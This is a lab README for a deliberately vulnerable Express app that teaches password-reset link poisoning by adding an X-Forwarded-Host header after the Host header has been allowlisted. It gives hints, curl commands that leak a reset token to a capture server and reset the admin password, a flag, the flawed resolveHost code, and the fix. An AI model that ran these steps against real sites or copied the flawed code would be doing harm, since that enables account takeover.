# Password Reset — Hard (X-Forwarded-Host Bypass)

**Category:** 01-auth (Login/Signup)
**Stack:** Node.js / Express
**Difficulty:** Hard — Host is properly allowlisted; the fix has a blind spot

## Real-World Context

Directly matches the natural "next thing to try" documented across multiple real Host Header Injection writeups: once `Host` is locked down with an allowlist, `X-Forwarded-Host` (a header real reverse proxies use, and which needs to be stripped/validated by a trusted proxy to be safe) is often left unchecked entirely — silently reopening the exact same bug.

## Objective

Sending a malicious `Host` header directly no longer works — confirm that first. Find the header that still lets you poison the link anyway.

Flag: `FLAG{password_reset_hard_ok}`

## How to Run

```bash
chmod +x run.sh
./run.sh   # port 8603
```
Visit: `http://localhost:8603/forgot-password`

Same `capture-server.py` companion script as the medium tier is included here.

## Tools to Use

- **Burp Suite Repeater** — add a `X-Forwarded-Host` header manually (it's not sent by browsers by default) alongside a legitimate `Host` header, and compare behavior.
- **capture-server.py** — same as medium tier, catches the leaked token.
- **curl** with two `-H` flags — cleanest way to test this precisely.

## Hints

1. Confirm the direct `Host` header trick from the medium tier is now rejected outright.
2. This app is designed to run behind a reverse proxy — which means it likely trusts *some* header to learn the "real" original hostname when one is present, since `Host` itself would just say the proxy's own address in that setup. What's that header usually called?
3. Send a legitimate `Host` (so it passes the allowlist check) alongside an `X-Forwarded-Host` pointing at your capture server. Which one does the link actually end up using?

## Curl Hints

```bash
# Terminal 1:
python3 capture-server.py 9001

# Terminal 2 — Host is legit, X-Forwarded-Host is the attack:
curl -X POST http://localhost:8603/forgot-password \
  -H "Host: localhost:8603" \
  -H "X-Forwarded-Host: localhost:9001" \
  -d "username=admin"

# check server console — the link points at localhost:9001 despite the legit Host

curl "http://localhost:9001/reset-password?token=<token from the email>"
# capture-server.py's terminal shows the captured token

curl -X POST http://localhost:8603/reset-password -d "token=<captured token>&newPassword=hacked789"
```

## What's Actually Happening

```js
function resolveHost(req) {
  const rawHost = req.headers.host;
  if (!ALLOWED_HOSTS.includes(rawHost)) return null; // ✅ checked
  const forwardedHost = req.headers['x-forwarded-host'];
  return forwardedHost || rawHost; // 🚨 not checked at all
}
```
The fix correctly locked down `Host`, but the same trust problem was quietly reintroduced through a second header nobody applied the same rule to. Real fix: either don't trust `X-Forwarded-Host` at all, or apply the identical allowlist check to it — and ideally, have your actual reverse proxy strip any client-supplied `X-Forwarded-Host` before it ever reaches the application, so only the proxy's own trusted value can arrive.
